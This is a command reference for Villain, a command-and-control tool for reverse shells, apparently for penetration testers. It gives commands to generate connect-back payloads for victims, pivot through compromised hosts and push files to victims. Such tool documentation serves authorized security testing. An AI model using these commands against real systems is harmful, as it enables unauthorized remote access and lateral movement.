# Introduction

+ Villain is a high-level C2 utility for handling multiple reverse shells (TCP and reverse HTTP) in one place.
+ Built around a webSocket-based shell handler with a built-in "hook" payload generation system.
+ Includes the Socket Relay concept: connect back to an already caught shell and hop to new targets, chaining shells.
+ Supports threaded shells, file upload/transfer, and automatic shell hand-off between teammates.

# Commands

1. **Start Villain's core to accept shells on port 5555:**
```bash
$ villain -p 5555
```

2. **Generate a hook (the auto-connect-back JS/powershell snippet):**
```bash
$ villain -p 5555 --generate
```
+ Output includes the payload command to run on the victim; it auto beacons back to you.

3. **Manually generate a reverse shell one-liner for the target:**
```bash
$ villain -p 5555 --payload bash
$ villain -p 5555 --payload powershell
```

4. **Connect Villain to a colleague's running instance for shell sharing:**
```bash
$ villain -p 5555 --connect 10.0.0.5:5555
```

5. **Relay through an already caught shell (Socket Relay):**
```bash
$ villain -p 5555 --forward 10.0.0.5 1337
```
+ Any new shell that comes from that compromised box now relays back to you.

6. **Use Villain interactive commands after you catch a shell:**
```
shell 0    # switch into the caught shell session
upload /path/local/file    # push a file to the victim
```

## Options

+ `-p` sets the listening port for inbound shells and heartbeat sockets.
+ `-c`/`--connect` links Villain instances for team sharing of shells.
+ `-f`/`--forward` enables socket relay forwarding through a compromised host.
+ `-g`/`--generate` prints hook payloads for `bash` and `powershell` target types.

## Notes

+ Authorization: only run Villain against machines you are authorized to test.
+ Kali install: `apt install villain` (may need kali-rolling); or `pip install villain` in a venv.
+ Arch: `paru -S villain` or `pipx install villain` for an isolated setup.
